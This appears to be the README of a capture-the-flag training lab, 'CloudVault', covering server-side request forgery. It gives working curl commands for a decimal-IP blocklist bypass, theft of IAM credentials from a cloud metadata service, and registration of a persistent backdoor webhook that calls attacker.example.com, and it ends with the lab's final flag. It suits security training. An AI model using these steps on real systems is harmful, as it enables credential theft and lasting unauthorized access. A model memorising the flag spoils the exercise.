# CloudVault — Boss App

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Port:** 12000

---

## Scenario

CloudVault is a cloud document storage service. Its "import a document
from a URL" feature fetches whatever URL you give it server-side — a
naive blocklist is the only thing standing between that feature and
the instance's entire internal network, including its cloud credentials.

Your objective isn't just "reach something internal." It's **full,
persistent backdoor access** that survives independent of your
original foothold — a registered backdoor webhook, installed using
credentials the instance itself handed you.

## Quick Start

```bash
chmod +x run.sh
./run.sh   # port 12000
```

Visit: `http://localhost:12000`

Point Burp Suite at your browser before you start.

---

## Attack Chain

### Stage 1 — Blocklist Bypass → Internal Recon

`/import-document` rejects any URL whose raw text contains
`localhost`, `127.0.0.1`, or `0.0.0.0` — but never actually parses the
URL. A decimal-form IP address contains none of those substrings, and
every standard HTTP client resolves it identically to `127.0.0.1`.

```bash
curl -s -X POST http://localhost:12000/import-document \
  --data-urlencode "url=http://2130706433:19701/internal/service-registry"
```

This reveals the internal metadata service and admin API's ports.

### Stage 2 — Cloud Metadata Credential Theft

The discovered metadata service is unauthenticated (IMDSv1-style).
List the IAM role, then steal its temporary credentials — through the
same SSRF vector.

```bash
curl -s -X POST http://localhost:12000/import-document \
  --data-urlencode "url=http://2130706433:19702/latest/meta-data/iam/security-credentials/CloudVaultInstanceRole"
```

Extract `AccessKeyId` and `SecretAccessKey` from the response.

### Stage 3 — Persistent Backdoor via Internal Admin API

The discovered admin API trusts anyone who presents valid instance
credentials — which you now have. Register a backdoor webhook that
will be called on every future admin login, indefinitely: a foothold
that doesn't depend on the original SSRF bug ever being exploitable
again.

```bash
curl -s -X POST http://localhost:12000/import-document \
  --data-urlencode "url=http://2130706433:19703/admin/register-backdoor-webhook?url=http://attacker.example.com/collect&accessKeyId=<stolen AccessKeyId>&secretAccessKey=<stolen SecretAccessKey>"
```

**FINAL FLAG:** `CV{blocklist_bypass_metadata_theft_backdoor_webhook_full_chain}`

---

## Progress Check

```bash
curl -s http://localhost:12000/api/chain-status
```

---

## Chain Summary

```
[Stage 1]  Naive substring blocklist → decimal-IP bypass → internal recon
    ↓
[Stage 2]  Unauthenticated metadata service → IAM credentials stolen
    ↓
[Stage 3]  Stolen credentials trusted by internal admin API → persistent backdoor webhook
    ↓
[Owned]    Backdoor survives independent of the original SSRF ever firing again
```

Each stage is a technique from this category's standalone labs
(Lab 1: blocklist bypass, Lab 4: cloud metadata, Lab 7's persistence
theme) — chained into the kind of real, escalating compromise a single
SSRF finding can actually lead to in production.
